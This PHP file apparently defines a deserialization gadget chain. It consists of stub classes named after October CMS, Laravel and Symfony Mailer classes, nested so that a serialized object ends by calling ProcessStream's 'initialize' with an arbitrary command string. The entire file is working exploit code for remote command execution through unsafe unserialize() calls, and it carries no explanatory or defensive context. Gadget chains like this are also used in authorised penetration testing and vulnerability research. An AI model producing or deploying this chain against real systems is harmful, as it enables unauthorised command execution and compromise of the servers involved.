<?php

namespace October\Rain\Extension
{
    class Extendable
    {
        public $implement;

        public function __construct($command)
        {
            $this->implement = [new \Illuminate\Validation\Rules\RequiredIf($command)];
        }
    }
}

namespace Illuminate\Validation\Rules
{
    class RequiredIf
    {
        public $condition;

        public function __construct($command)
        {
            $this->condition = [
                new \Symfony\Component\Mailer\Transport\Smtp\Stream\ProcessStream($command),
                'initialize'
            ];
        }
    }
}

namespace Symfony\Component\Mailer\Transport\Smtp\Stream
{
    class ProcessStream
    {
        private $command;

        public function __construct($command)
        {
            $this->command = $command;
        }
    }
}
